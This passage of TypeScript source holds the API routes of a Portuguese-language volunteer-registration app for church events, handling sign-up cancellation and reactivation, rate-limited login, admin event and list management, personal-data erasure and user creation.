    return resposta({ inscricao: respostaVoluntario(linha, evento, base.aparencia) });
  },

  'POST /inscricao/cancelar': async ({ corpo }) => {
    const t = verificar<{ id: string }>(corpo.token);
    if (!t) throw new ErroHttp(401, 'Seu acesso expirou. Volte ao início e informe CPF e nascimento de novo.');
    const base = await carregarBase();
    const inscricoes = await db().lerFresco('Inscricoes');
    const atual = inscricoes.find((i) => i.id === t.id);
    if (!atual || atual.status === 'Cancelada') throw new ErroHttp(404, 'Inscrição não encontrada.');
    const evento = buscarEvento(base.eventos, atual.evento_id);
    if (evento.situacao !== 'Aberto') throw new ErroHttp(409, 'As inscrições estão encerradas. Para cancelar, procure a organização.');
    const linha = { ...atual, status: 'Cancelada', atualizado_em: agoraBR() };
    delete (linha as any)._linha;
    await db().atualizar('Inscricoes', Number(atual._linha), linha);
    return resposta({ ok: true });
  },

  // Quem cancelou pelo app e voltou: a MESMA linha volta para Pendente, com os dados revisados.
  'POST /inscricao/reativar': async ({ corpo }) => {
    const t = verificar<{ id: string; reativar?: boolean }>(corpo.token);
    if (!t?.reativar) throw new ErroHttp(401, 'Seu acesso expirou. Volte ao início e informe CPF e nascimento de novo.');
    const base = await carregarBase();
    const inscricoes = await db().lerFresco('Inscricoes');
    const atual = inscricoes.find((i) => i.id === t.id);
    if (!atual) throw new ErroHttp(404, 'Inscrição não encontrada.');
    const evento = buscarEvento(base.eventos, atual.evento_id);
    const token = assinar({ id: atual.id }, 7200);
    // A internet caiu depois de reativar e o site tentou de novo: devolve o que já está gravado.
    if (atual.status !== 'Cancelada') return resposta({ inscricao: respostaVoluntario(atual, evento, base.aparencia), token });
    if (evento.situacao !== 'Aberto') throw new ErroHttp(409, 'As inscrições deste evento estão encerradas.');
    const outraAtiva = inscricoes.some((i) => i.id !== atual.id && i.evento_id === atual.evento_id && mesmoCPF(i.cpf, atual.cpf) && i.status !== 'Cancelada');
    if (outraAtiva) throw new ErroHttp(409, 'Este CPF já tem inscrição neste evento. Volte ao início para ver ou editar.');
    const dados = validarInscricao({ ...corpo.dados, cpf: atual.cpf, nascimento: atual.nascimento }, evento, base.listas, base.pontos, base.campos);
    // As vans antigas são apagadas: a vaga pode ter ido para outra pessoa depois do cancelamento.
    const linha = { ...atual, ...dados, status: 'Pendente', van_ida: '', van_volta: '', atualizado_em: agoraBR() };
    delete (linha as any)._linha;
    await db().atualizar('Inscricoes', Number(atual._linha), linha);
    return resposta({ inscricao: respostaVoluntario(linha, evento, base.aparencia), token });
  },

  // ----------------------------------------------------------------- login
  'POST /auth/login': async ({ corpo, seguro }) => {
    const login = normalizarLogin(corpo.login ?? corpo.cpf).slice(0, 60);
    const senha = String(corpo.senha ?? '');
    if (await planilhaFalhando()) {
      // Sem planilha funcionando: só o acesso de emergência (login e senha inicial do Netlify), para configurar a conexão.
      if (tentativasEmergencia.ate > Date.now() && tentativasEmergencia.n >= 5) {
        throw new ErroHttp(429, 'Muitas tentativas erradas. Aguarde 15 minutos.');
      }
      if (!confereEmergencia(login, senha)) {
        if (tentativasEmergencia.ate < Date.now()) Object.assign(tentativasEmergencia, { n: 0, ate: Date.now() + 15 * 60_000 });
        tentativasEmergencia.n++;
        throw new ErroHttp(401, 'Usuário ou senha incorretos.');
      }
      const token = assinar({ u: loginEmergencia(), v: 'cfg' }, 2 * 60 * 60);
      const s: Sessao = { login: loginEmergencia(), nome: 'ADMINISTRADOR (configuração)', perfil: PERFIL_ADMIN, permissoes: [], trocar_senha: false, configuracao: true };
      return resposta(s, 200, { 'Set-Cookie': cookieSessao(token, seguro) });
    }
    const usuarios = await db().lerFresco('Usuarios');
    const u = usuarios.find((x) => ehOLogin(x, login) && sim(x.ativo));
    const falha = new ErroHttp(401, 'Usuário ou senha incorretos.');
    if (!u) {
      await conferirSenha(senha, '');
      throw falha;
    }
    const bloqueio = Number(u.bloqueado_ate) || 0;
    if (bloqueio > Date.now()) {
      const min = Math.ceil((bloqueio - Date.now()) / 60_000);
      throw new ErroHttp(429, `Acesso bloqueado por segurança. Tente de novo em ${min} minuto(s).`);
    }
    const ok = await conferirSenha(senha, u.senha_hash);
    const { _linha, ...linha } = u;
    if (!ok) {
      const tentativas = (Number(u.tentativas) || 0) + 1;
      const bloquear = tentativas >= 5;
      await db().atualizar('Usuarios', Number(_linha), {
        ...linha,
        tentativas: bloquear ? '0' : String(tentativas),
        bloqueado_ate: bloquear ? String(Date.now() + 15 * 60_000) : '',
      });
      if (bloquear) throw new ErroHttp(429, 'Muitas tentativas erradas. O acesso foi bloqueado por 15 minutos.');
      throw falha;
    }
    if (u.tentativas !== '0' || u.bloqueado_ate) {
      await db().atualizar('Usuarios', Number(_linha), { ...linha, tentativas: '0', bloqueado_ate: '' });
    }
    const token = assinar({ u: loginDe(u), v: u.versao_sessao || '1' }, DURACAO_SESSAO);
    const s = await sessaoAtualPorLinha(u);
    return resposta(s, 200, { 'Set-Cookie': cookieSessao(token, seguro) });
  },

  'POST /auth/sair': async ({ seguro }) => resposta({ ok: true }, 200, { 'Set-Cookie': cookieSair(seguro) }),

  'GET /auth/eu': async ({ req }) => {
    const s = await sessaoAtual(req);
    if (!s) throw new ErroHttp(401, 'Não conectado.');
    return resposta(sessaoPublica(s));
  },

  'POST /auth/trocar-senha': async ({ req, corpo, seguro }) => {
    const s = await sessaoAtual(req);
    if (!s) throw new ErroHttp(401, 'Sua sessão expirou. Entre novamente.');
    const nova = String(corpo.nova ?? '');
    if (!(await conferirSenha(String(corpo.atual ?? ''), s.linha.senha_hash))) {
      throw new ErroHttp(422, 'A senha atual está errada.', { atual: 'Senha atual errada' });
    }
    const erro = erroSenha(nova);
    if (erro) throw new ErroHttp(422, erro, { nova: erro });
    if (nova === corpo.atual) throw new ErroHttp(422, 'A nova senha precisa ser diferente da atual.', { nova: 'Use uma senha diferente' });
    const usuarios = await db().lerFresco('Usuarios');
    const u = usuarios.find((x) => loginDe(x) === s.login)!;
    const { _linha, ...linha } = u;
    const versao = String((Number(u.versao_sessao) || 1) + 1);
    await db().atualizar('Usuarios', Number(_linha), {
      ...linha, senha_hash: await gerarHashSenha(nova), trocar_senha: 'Não', versao_sessao: versao,
    });
    const token = assinar({ u: loginDe(u), v: versao }, DURACAO_SESSAO);
    return resposta({ ...sessaoPublica(s), trocar_senha: false }, 200, { 'Set-Cookie': cookieSessao(token, seguro) });
  },

  // ----------------------------------------------------------------- painel
  'GET /admin/eventos': async ({ req }) => {
    exigir(await sessaoAtual(req));
    const base = await carregarBase();
    return resposta(base.eventos.sort((a, b) => b.data.localeCompare(a.data)));
  },

  'POST /admin/eventos': async ({ req, corpo }) => {
    exigir(await sessaoAtual(req), 'menu_eventos');
    const e = corpo.evento ?? {};
    const erros: Record<string, string> = {};
    const evento: Evento = {
      id: typeof e.id === 'string' && e.id ? e.id : randomUUID(),
      nome: limitar(e.nome),
      data: /^\d{4}-\d{2}-\d{2}$/.test(e.data ?? '') ? e.data : '',
      local: limitar(e.local),
      regiao: limitar(e.regiao),
      situacao: e.situacao === 'Aberto' ? 'Aberto' : 'Fechado',
      horarios_van: (Array.isArray(e.horarios_van) ? e.horarios_van : [])
        .filter((h: any) => /^\d{2}:\d{2}$/.test(h?.hora ?? '') && Object.values(CHEGADAS).includes(h?.chegada))
        .map((h: any) => ({ hora: h.hora, chegada: h.chegada })),
      lugares_van: Math.max(1, Math.min(100, Number(e.lugares_van) || 14)),
      aviso_inscricao: String(e.aviso_inscricao ?? '').slice(0, 2000),
      aviso_volta: String(e.aviso_volta ?? '').slice(0, 2000),
      link_grupo: String(e.link_grupo ?? '').trim().slice(0, 300),
      demais_localidades: DEMAIS_VAZIO,
      criado_em: '',
    };
    if (!evento.nome) erros.nome = 'Informe o nome do evento';
    if (!evento.data) erros.data = 'Informe a data';
    if (evento.link_grupo && !/^https:\/\//.test(evento.link_grupo)) erros.link_grupo = 'O link precisa começar com https://';
    if (Object.keys(erros).length) throw new ErroHttp(422, 'Confira os campos destacados.', erros);

    const linhas = await db().lerFresco('Eventos');
    const atual = linhas.find((l) => l.id === evento.id);
    if (atual) {
      evento.criado_em = atual.criado_em;
      // Os números das demais localidades são editados no Resumo: o cadastro do evento não mexe neles.
      evento.demais_localidades = lerDemais(atual.demais_localidades);
      await db().atualizar('Eventos', Number(atual._linha), eventoParaLinha(evento));
    } else {
      evento.criado_em = agoraBR();
      await db().adicionar('Eventos', [eventoParaLinha(evento)]);
    }
    return resposta(evento);
  },

  'PUT /admin/eventos/demais-localidades': async ({ req, corpo }) => {
    exigir(await sessaoAtual(req), 'menu_eventos');
    const linhas = await db().lerFresco('Eventos');
    const atual = linhas.find((l) => l.id && l.id === corpo.id);
    if (!atual) throw new ErroHttp(404, 'Evento não encontrado. Recarregue a página.');
    const evento = lerEvento(atual);
    evento.demais_localidades = lerDemais(corpo.demais_localidades);
    await db().atualizar('Eventos', Number(atual._linha), eventoParaLinha(evento));
    return resposta(evento);
  },

  'POST /admin/eventos/apagar-dados': async ({ req, corpo }) => {
    exigir(await sessaoAtual(req), 'menu_eventos');
    const base = await carregarBase();
    const evento = buscarEvento(base.eventos, corpo.id);
    if (evento.situacao === 'Aberto') throw new ErroHttp(409, 'Feche o evento antes de apagar os dados pessoais.');
    const inscricoes = await db().lerFresco('Inscricoes');
    const pessoais = ['nome', 'whatsapp', 'cpf', 'nascimento', 'pastor', 'celular_pastor', 'outra_habilidade', 'observacao_admin',
      // respostas abertas das perguntas extras podem ter dados pessoais; as de opção ficam para os relatórios
      ...base.campos.filter((c) => !tipoComOpcoes(c.tipo) && c.tipo !== 'sim_nao' && c.tipo !== 'numero').map((c) => c.chave)];
    const itens = inscricoes
      .filter((i) => i.evento_id === evento.id && i.nome !== '(DADOS APAGADOS)')
      .map(({ _linha, ...l }) => ({
        numeroLinha: Number(_linha),
        linha: { ...l, ...Object.fromEntries(pessoais.map((c) => [c, ''])), nome: '(DADOS APAGADOS)' },
      }));
    await db().atualizarVarias('Inscricoes', itens);
    return resposta({ apagadas: itens.length });
  },

  'GET /admin/inscricoes': async ({ req, url }) => {
    const s = exigir(await sessaoAtual(req), 'menu_resumo', 'menu_inscricoes', 'menu_vans', 'menu_relatorios');
    const eventoId = url.searchParams.get('evento_id');
    const linhas = await db().ler('Inscricoes');
    const ver = s.permissoes.includes('ver_dados_pessoais');
    return resposta(linhas.filter((l) => l.id && l.evento_id === eventoId).map((l) => inscricaoParaPainel(l, ver)));
  },

  // Consultar inscrições: só nome, equipe e dados do pastor das inscrições ativas (nada de CPF, telefone etc.).
  // Sem "equipe": só a contagem por equipe. Com "equipe": as pessoas dela. Todas as equipes de uma vez: só Administrador.
  'GET /admin/consulta': async ({ req, url }) => {
    const s = exigir(await sessaoAtual(req), 'menu_consultar');
    const eventoId = url.searchParams.get('evento_id');
    const equipe = url.searchParams.get('equipe');
    const todas = url.searchParams.get('todas') === '1';
    if (todas && s.perfil !== PERFIL_ADMIN) throw new ErroHttp(403, 'Só o perfil Administrador pode consultar todas as equipes de uma vez.');
    const ativas = (await db().ler('Inscricoes')).filter(
      (l) => l.id && l.evento_id === eventoId && l.status !== 'Cancelada' && l.status !== 'Recusada',
    );
    const contagem: Record<string, number> = {};
    for (const l of ativas) contagem[l.equipe ?? ''] = (contagem[l.equipe ?? ''] ?? 0) + 1;
    const pessoas = todas || equipe !== null ? ativas.filter((l) => todas || (l.equipe ?? '') === equipe) : [];
    return resposta({
      contagem, // chave "" = sem equipe
      pessoas: pessoas.map((l) => ({ nome: l.nome, equipe: l.equipe, pastor: l.pastor, celular_pastor: l.celular_pastor })),
    });
  },

  'PATCH /admin/inscricoes': async ({ req, corpo }) => {
    const s = exigir(await sessaoAtual(req), 'editar_inscricoes', 'editar_vans');
    const podeStatus = s.permissoes.includes('editar_inscricoes');
    const podeVans = s.permissoes.includes('editar_vans');
    const alteracoes: any[] = (Array.isArray(corpo.alteracoes) ? corpo.alteracoes.slice(0, 500) : []).map((a: any) => ({
      id: a?.id,
      ...(podeStatus ? { status: a?.status, observacao_admin: a?.observacao_admin } : {}),
      ...(podeVans ? { van_ida: a?.van_ida, van_volta: a?.van_volta } : {}),
    }));
    const inscricoes = await db().lerFresco('Inscricoes');
    const porId = new Map(inscricoes.map((i) => [i.id, i]));
    const itens: { numeroLinha: number; linha: Record<string, string> }[] = [];
    for (const a of alteracoes) {
      const atual = porId.get(a?.id);
      if (!atual) continue;
      const { _linha, ...linha } = atual;
      if (a.status !== undefined && (STATUS as readonly string[]).includes(a.status)) linha.status = a.status;
      if (a.van_ida !== undefined) linha.van_ida = limitar(a.van_ida, 20);
      if (a.van_volta !== undefined) linha.van_volta = limitar(a.van_volta, 20);
      if (a.observacao_admin !== undefined) linha.observacao_admin = limitar(a.observacao_admin, 500);
      itens.push({ numeroLinha: Number(_linha), linha });
    }
    await db().atualizarVarias('Inscricoes', itens);
    return resposta({ alteradas: itens.length });
  },

  // Inscrição avulsa feita pelo Administrador: os mesmos dados do formulário público,
  // sem bloqueio de idade e mesmo com o evento fechado. CPF repetido no evento continua sendo recusado.
  'POST /admin/inscricoes/nova': async ({ req, corpo }) => {
    const s = exigir(await sessaoAtual(req));
    if (s.perfil !== PERFIL_ADMIN) throw new ErroHttp(403, 'Só o perfil Administrador pode fazer inscrições avulsas.');
    const base = await carregarBase();
    const evento = buscarEvento(base.eventos, corpo.evento_id);
    const dados = validarInscricao(corpo.dados ?? {}, evento, base.listas, base.pontos, base.campos, true);
    const agora = agoraBR();
    const linha: Record<string, string> = {
      ...dados,
      id: /^[0-9a-f-]{36}$/i.test(corpo.id_cliente ?? '') ? corpo.id_cliente : randomUUID(),
      evento_id: evento.id,
      criado_em: agora,
      atualizado_em: agora,
      status: 'Pendente',
      van_ida: '',
      van_volta: '',
      observacao_admin: limitar(`Inscrição avulsa feita por ${s.nome}`, 500),
    };
    const r = await db().adicionarUnico('Inscricoes', linha, [
      { colunas: ['id'] },
      { colunas: ['evento_id', 'cpf'], exceto: { coluna: 'status', valor: 'Cancelada' } },
    ]);
    if (!r.ok) {
      // Mesmo envio repetido (internet caiu e tentou de novo): devolve o que já está gravado.
      if (r.regra === 0) return resposta(inscricaoParaPainel(r.existente, true));
      throw new ErroHttp(409, `Este CPF já tem inscrição neste evento (${r.existente.nome}). Procure pelo nome na lista para alterar.`, { cpf: 'CPF já inscrito neste evento' });
    }
    return resposta(inscricaoParaPainel(linha, true), 201);
  },

  // A organização corrige equipe e transporte de ida de uma inscrição (mesmo com o evento fechado).
  'PUT /admin/inscricoes/dados': async ({ req, corpo }) => {
    const s = exigir(await sessaoAtual(req), 'editar_inscricoes');
    const base = await carregarBase();
    const inscricoes = await db().lerFresco('Inscricoes');
    const atual = [...inscricoes].reverse().find((i) => i.id && i.id === corpo.id);
    if (!atual) throw new ErroHttp(404, 'Inscrição não encontrada. Clique em Atualizar.');
    const evento = buscarEvento(base.eventos, atual.evento_id);
    const d = corpo.dados ?? {};
    const erros: Record<string, string> = {};
    const { _linha, ...linha } = atual;

    // Equipe: uma da lista (ou a que a pessoa já tinha) ou vazio = sem equipe.
    const equipe = limitar(d.equipe);
    if (equipe && !base.listas.equipe.includes(equipe) && equipe !== atual.equipe) erros.equipe = 'Escolha uma equipe da lista';
    linha.equipe = equipe;

    // Ida: as mesmas regras da inscrição. Pontos desativados continuam valendo para quem já estava neles.
    const tipo = limitar(d.tipo_ida);
    linha.horario_van_ida = '';
    linha.municipio_embarque = '';
    linha.ponto_embarque = '';
    linha.chegada = '';
    if (tipo === TIPOS_IDA.van) {
      const h = evento.horarios_van.find((x) => x.hora === d.horario_van_ida);
      if (!h) erros.horario_van_ida = 'Escolha o horário da van';
      else {
        linha.horario_van_ida = h.hora;
        linha.chegada = h.chegada;
      }
      linha.municipio_embarque = limitar(d.municipio_embarque);
      linha.ponto_embarque = limitar(d.ponto_embarque, 200);
      const valePonto = (p: { municipio: string; nome: string; ativo: boolean }) =>
        p.ativo || (p.municipio === atual.municipio_embarque && p.nome === atual.ponto_embarque);
      if (!base.pontos.some((p) => valePonto(p) && p.municipio === linha.municipio_embarque)) erros.municipio_embarque = 'Escolha o município';
      else if (!base.pontos.some((p) => valePonto(p) && p.municipio === linha.municipio_embarque && p.nome === linha.ponto_embarque)) {
        erros.ponto_embarque = 'Escolha o ponto de embarque';
      }
    } else if (tipo === TIPOS_IDA.propriaSexta) {
      linha.chegada = CHEGADAS_SEXTA.includes(d.chegada) ? String(d.chegada) : '';
      if (!linha.chegada) erros.chegada = 'Escolha o horário de chegada';
    } else if (tipo === TIPOS_IDA.propriaSabado) {
      linha.chegada = CHEGADAS.sabadoCedo;
    } else {
      erros.tipo_ida = 'Escolha como vai chegar';
    }
    linha.tipo_ida = tipo;
    linha.dia_chegada = linha.chegada ? (linha.chegada === CHEGADAS.sabadoCedo ? 'SÁBADO' : 'SEXTA') : '';
    if (Object.keys(erros).length) throw new ErroHttp(422, 'Confira os campos destacados.', erros);

    // Mudou de van ou de horário: a van da ida organizada antes não vale mais.
    if (linha.tipo_ida !== atual.tipo_ida || linha.horario_van_ida !== atual.horario_van_ida) linha.van_ida = '';
    linha.atualizado_em = agoraBR();
    await db().atualizar('Inscricoes', Number(_linha), linha);
    return resposta(inscricaoParaPainel(linha, s.permissoes.includes('ver_dados_pessoais')));
  },

  'GET /admin/listas': async ({ req }) => {
    exigir(await sessaoAtual(req));
    const t = await db().lerVarias(['Listas', 'Pontos']);
    return resposta({ listas: lerListas(t.Listas), pontos: lerPontos(t.Pontos) });
  },

  'PUT /admin/listas': async ({ req, corpo }) => {
    exigir(await sessaoAtual(req), 'menu_listas');
    const tipo = corpo.tipo as TipoLista;
    if (!(tipo in TIPOS_LISTA)) throw new ErroHttp(422, 'Lista desconhecida.');
    const itens: string[] = [...new Set<string>((Array.isArray(corpo.itens) ? corpo.itens : []).map((i: unknown) => limitar(i)).filter(Boolean))];
    if (!itens.length) throw new ErroHttp(422, 'A lista precisa ter pelo menos um item.');
    const linhas = await db().lerFresco('Listas');
    const outras = linhas.filter((l) => l.tipo !== tipo).map(({ _linha, ...l }) => l);
    await db().substituirTudo('Listas', [...outras, ...itens.map((valor, i) => ({ tipo, valor, ordem: String(i + 1) }))]);
    return resposta({ ok: true });
  },

  'PUT /admin/pontos': async ({ req, corpo }) => {
    exigir(await sessaoAtual(req), 'menu_listas');
    const pontos = (Array.isArray(corpo.pontos) ? corpo.pontos : [])
      .map((p: any) => ({ municipio: limitar(p?.municipio).toUpperCase(), nome: limitar(p?.nome, 200), ativo: p?.ativo === false ? 'Não' : 'Sim' }))
      .filter((p: any) => p.municipio && p.nome);
    await db().substituirTudo('Pontos', pontos);
    return resposta({ ok: true });
  },

  'PUT /admin/aparencia': async ({ req, corpo }) => {
    const s = exigir(await sessaoAtual(req), 'menu_aparencia', 'menu_identidade');
    // Cada menu só mexe nos seus campos: o que não for do menu liberado continua como está na planilha.
    const salva = lerAparencia(await db().lerFresco('Config'));
    const ehIdentidade = (k: string) => (CAMPOS_IDENTIDADE as readonly string[]).includes(k);
    const pode = (k: string) => s.permissoes.includes(ehIdentidade(k) ? 'menu_identidade' : 'menu_aparencia');
    const recebida = corpo.aparencia ?? {};
    const a: Record<string, unknown> = Object.fromEntries(
      (Object.keys(APARENCIA_PADRAO) as (keyof Aparencia)[]).map((k) => [k, pode(k) && recebida[k] !== undefined ? recebida[k] : salva[k]]),
    );
    const erros: Record<string, string> = {};
    const nova: Aparencia = { ...APARENCIA_PADRAO };
    for (const k of Object.keys(APARENCIA_PADRAO) as (keyof Aparencia)[]) {
      if (a[k] !== undefined) (nova as any)[k] = k === 'desfoque' ? Math.max(0, Math.min(30, Number(a[k]) || 0)) : String(a[k]);
    }
    for (const k of ['cor_primaria', 'cor_secundaria', 'cor_fundo', 'cor_escura'] as const) {
      if (!/^#[0-9a-fA-F]{6}$/.test(nova[k])) erros[k] = 'Use uma cor no formato #RRGGBB';
    }
    // Identidade visual: só valores do catálogo.
    for (const k of ['fonte_titulos', 'fonte_texto', 'fonte_destaque'] as const) {
      if (!fonteValida(nova[k], k)) erros[k] = k === 'fonte_texto' ? 'Escolha uma fonte boa para leitura' : 'Fonte desconhecida';
    }
    if (!(nova.elemento_capa in ELEMENTOS)) nova.elemento_capa = APARENCIA_PADRAO.elemento_capa;
    if (!(nova.elemento_painel in ELEMENTOS)) nova.elemento_painel = APARENCIA_PADRAO.elemento_painel;
    if (!(nova.fundo_capa in FUNDOS_CAPA)) nova.fundo_capa = APARENCIA_PADRAO.fundo_capa;
    nova.inicio_faixa = nova.elemento_capa === 'nenhum' ? 'Não' : 'Sim';
    if (nova.logo && !/^data:image\/(png|jpeg|webp);base64,[A-Za-z0-9+/=]+$/.test(nova.logo)) erros.logo = 'Imagem inválida';
    if (nova.logo.length > 45000) erros.logo = 'Imagem grande demais. Use uma imagem menor.';
    if (nova.link_grupo_padrao && !/^https:\/\//.test(nova.link_grupo_padrao)) erros.link_grupo_padrao = 'O link precisa começar com https://';
    nova.nome_app = limitar(nova.nome_app, 60) || APARENCIA_PADRAO.nome_app;
    nova.subtitulo = limitar(nova.subtitulo, 120);
    nova.texto_rodape = limitar(nova.texto_rodape, 200);
    nova.texto_lgpd = String(nova.texto_lgpd).slice(0, 1000) || APARENCIA_PADRAO.texto_lgpd;
    // Tela inicial: títulos e textos curtos, listas com até 12 linhas.
    const linhasAte = (t: string, n: number, max: number) =>
      String(t ?? '').split('\n').map((l) => l.replace(/\s+/g, ' ').trim().slice(0, max)).filter(Boolean).slice(0, n).join('\n');
    nova.inicio_requisitos = linhasAte(nova.inicio_requisitos, 12, 160);
    nova.inicio_passos = linhasAte(nova.inicio_passos, 12, 160);
    for (const k of ['inicio_selo', 'inicio_requisitos_titulo', 'inicio_passos_titulo', 'inicio_botao', 'inicio_botao_fechado', 'inicio_sem_evento_titulo', 'inicio_fechado_titulo'] as const) {
      nova[k] = limitar(nova[k], 120);
    }
    nova.inicio_sem_evento_texto = String(nova.inicio_sem_evento_texto ?? '').slice(0, 600);
    nova.inicio_fechado_texto = String(nova.inicio_fechado_texto ?? '').slice(0, 600);
    if (!nova.inicio_botao) erros.inicio_botao = 'O botão precisa de um texto';
    if (!nova.inicio_botao_fechado) erros.inicio_botao_fechado = 'O botão precisa de um texto';
    if (Object.keys(erros).length) throw new ErroHttp(422, 'Confira os campos destacados.', erros);
    // A ordem do Resumo só muda pela rota própria (Administrador): aqui fica sempre a que está salva.
    nova.resumo_ordem = salva.resumo_ordem;
    await db().substituirTudo('Config', Object.entries(nova).map(([chave, valor]) => ({ chave, valor: String(valor) })));
    return resposta(nova);
  },

  'PUT /admin/resumo-ordem': async ({ req, corpo }) => {
    const s = exigir(await sessaoAtual(req));
    if (s.perfil !== PERFIL_ADMIN) throw new ErroHttp(403, 'Só o perfil Administrador pode mudar a ordem do Resumo.');
    const ordem = lerOrdemResumo(JSON.stringify(corpo.ordem ?? {}));
    const salva = lerAparencia(await db().lerFresco('Config'));
    salva.resumo_ordem = ordem.secoes.length || ordem.cards.length ? JSON.stringify(ordem) : '';
    await db().substituirTudo('Config', Object.entries(salva).map(([chave, valor]) => ({ chave, valor: String(valor) })));
    return resposta({ ok: true });
  },

  'GET /admin/campos': async ({ req }) => {
    exigir(await sessaoAtual(req));
    return resposta(lerCampos(await db().ler('Campos')));
  },

  'PUT /admin/campos': async ({ req, corpo }) => {
    exigir(await sessaoAtual(req), 'menu_formulario');
    const recebidos: any[] = Array.isArray(corpo.campos) ? corpo.campos.slice(0, 100) : [];
    const atuais = lerCampos(await db().lerFresco('Campos'));
    const base = await carregarBase();
    const chavesUsadas = atuais.map((c) => c.chave);
    const erros: Record<string, string> = {};
    const campos: CampoExtra[] = recebidos.map((c, i) => {
      const existente = atuais.find((a) => a.id === c?.id);
      const tipo = (c?.tipo in TIPOS_CAMPO ? c.tipo : 'texto') as CampoExtra['tipo'];
      const rotulo = limitar(c?.rotulo, 200);
      const opcoes = [...new Set<string>((Array.isArray(c?.opcoes) ? c.opcoes : []).map((o: unknown) => limitar(o, 100)).filter(Boolean))];
      if (!rotulo) erros[`${i}.rotulo`] = 'Escreva a pergunta';
      if (tipoComOpcoes(tipo) && opcoes.length < 2) erros[`${i}.opcoes`] = 'Coloque pelo menos 2 opções';
      let chave = existente?.chave;
      if (!chave) {
        chave = gerarChave(rotulo, chavesUsadas);
        chavesUsadas.push(chave);
      }
      return {
        id: existente?.id ?? randomUUID(),
        chave,
        evento_id: base.eventos.some((e) => e.id === c?.evento_id) ? c.evento_id : '',
        local: (c?.local in LOCAIS_CAMPO ? c.local : 'extra') as CampoExtra['local'],
        rotulo,
        ajuda: limitar(c?.ajuda, 300),
        tipo,
        opcoes: tipoComOpcoes(tipo) ? opcoes : [],
        obrigatorio: c?.obrigatorio === true,
        ativo: c?.ativo !== false,
        ordem: i + 1,
      };
    });
    if (Object.keys(erros).length) throw new ErroHttp(422, 'Confira as perguntas destacadas.', erros);
    // Perguntas removidas continuam com a coluna e as respostas na planilha.
    await db().garantirColunas('Inscricoes', campos.map((c) => c.chave));
    await db().substituirTudo(
      'Campos',
      campos.map((c) => ({
        id: c.id, chave: c.chave, evento_id: c.evento_id, local: c.local, rotulo: c.rotulo, ajuda: c.ajuda, tipo: c.tipo,
        opcoes: c.opcoes.join('\n'), obrigatorio: c.obrigatorio ? 'Sim' : 'Não', ativo: c.ativo ? 'Sim' : 'Não', ordem: String(c.ordem),
      })),
    );
    return resposta(campos);
  },

  'GET /admin/conexao': async ({ req }) => {
    exigirAdministrador(await sessaoAtual(req));
    const salva = await lerConexao();
    return resposta({
      modo: estadoAtual.modo,
      metodo: estadoAtual.metodo ?? null,
      url: estadoAtual.url ?? '',
      origem: estadoAtual.origem,
      planilha_id: estadoAtual.planilha_id,
      email: estadoAtual.email,
      atualizado_em: salva?.atualizado_em ?? '',
      atualizado_por: salva?.atualizado_por ?? '',
      funcionando: !(await planilhaFalhando()),
      versao_script: versaoDoScript(),
      versao_atual: VERSAO_SCRIPT_ATUAL,
    });
  },

  // Token atual do script, para copiar o código atualizado sem trocar de token (só Administrador).
  'GET /admin/conexao/token': async ({ req }) => {
    exigirAdministrador(await sessaoAtual(req));
    const salva = await lerConexao();
    if (salva?.metodo !== 'appsscript') throw new ErroHttp(404, 'A conexão atual não usa o script da planilha.');
    return resposta({ token: salva.chave });
  },

  'POST /admin/conexao/testar': async ({ req, corpo }) => {
    exigirAdministrador(await sessaoAtual(req));
    const c = await validarConexaoRecebida(corpo);
    const { titulo } = await testarComMensagem(c);
    return resposta({ titulo });
  },

  'PUT /admin/conexao': async ({ req, corpo }) => {
    const s = exigirAdministrador(await sessaoAtual(req));
    const c = await validarConexaoRecebida(corpo);
    const { titulo, id } = await testarComMensagem(c);
    const planilha_id = c.metodo === 'appsscript' ? id : c.planilha_id;
    const mudouPlanilha = planilha_id !== estadoAtual.planilha_id;
    await salvarConexao({ ...c, planilha_id, atualizado_por: s.login });
    // Ao trocar de planilha, usuários e senhas passam a ser os da planilha nova: é preciso entrar de novo.
    return resposta({ titulo, entrar_de_novo: !!s.configuracao || mudouPlanilha });
  },

  // Visitas do site (sem dados pessoais). Não usa a planilha.
  'POST /visita': async ({ corpo }) => {
    const brutos: any[] = Array.isArray(corpo.eventos) ? corpo.eventos.slice(0, 20) : [];
    const eventos: EventoVisita[] = brutos
      .filter((e) => typeof e?.s === 'string' && /^[a-z0-9]{8,40}$/i.test(e.s) && (TIPOS_VISITA as readonly string[]).includes(e.tipo))
      .map((e) => ({
        s: e.s,
        tipo: e.tipo,
        tela: e.tela ? (e.tela in TELAS_VISITA ? e.tela : 'outras') : undefined,
        dispositivo: ['celular', 'tablet', 'computador'].includes(e.dispositivo) ? e.dispositivo : undefined,
        origem: ['whatsapp', 'instagram', 'facebook', 'google', 'direto', 'outro'].includes(e.origem) ? e.origem : undefined,
      }));
    if (eventos.length) await registrarVisitas(eventos);
    return resposta({ ok: true });
  },

  'GET /admin/visitas': async ({ req, url }) => {
    exigir(await sessaoAtual(req), 'menu_visitas');
    return resposta(await resumoVisitas(url.searchParams.get('dia') ?? undefined));
  },

  'GET /admin/usuarios': async ({ req }) => {
    exigir(await sessaoAtual(req), 'menu_usuarios');
    const t = await db().lerVarias(['Usuarios', 'Perfis']);
    const usuarios: UsuarioPublico[] = t.Usuarios.filter((u) => loginDe(u)).map((u) => ({
      login: loginDe(u), nome: u.nome, perfil: u.perfil, ativo: sim(u.ativo),
      trocar_senha: sim(u.trocar_senha), criado_em: u.criado_em,
    }));
    return resposta({ usuarios, perfis: lerPerfis(t.Perfis) });
  },

  'POST /admin/usuarios': async ({ req, corpo }) => {
    const s = exigir(await sessaoAtual(req), 'menu_usuarios');
    const login = normalizarLogin(corpo.login);
    const nome = limitar(corpo.nome).toUpperCase();
    const perfil = String(corpo.perfil ?? '');
    const erros: Record<string, string> = {};
    if (erroLogin(login)) erros.login = erroLogin(login);
    if (erroNome(nome)) erros.nome = erroNome(nome);
    const t = await db().lerVarias(['Perfis']);
    const escolhido = lerPerfis(t.Perfis).find((p) => p.nome === perfil);
    if (!escolhido) erros.perfil = 'Escolha um perfil';
    else conferirAlcance(s, escolhido);
    if (Object.keys(erros).length) throw new ErroHttp(422, 'Confira os campos destacados.', erros);
    const usuarios = await db().lerFresco('Usuarios');
    if (usuarios.some((u) => loginDe(u) === login)) throw new ErroHttp(409, 'Já existe um usuário com este login.', { login: 'Login já cadastrado' });
    const senha = gerarSenhaProvisoria();
    await db().adicionar('Usuarios', [{
      login, cpf: '', nome, perfil, senha_hash: await gerarHashSenha(senha), trocar_senha: 'Sim',
      tentativas: '0', bloqueado_ate: '', versao_sessao: '1', ativo: 'Sim', criado_em: agoraBR(),
    }]);
    return resposta({ senha_provisoria: senha }, 201);
  },

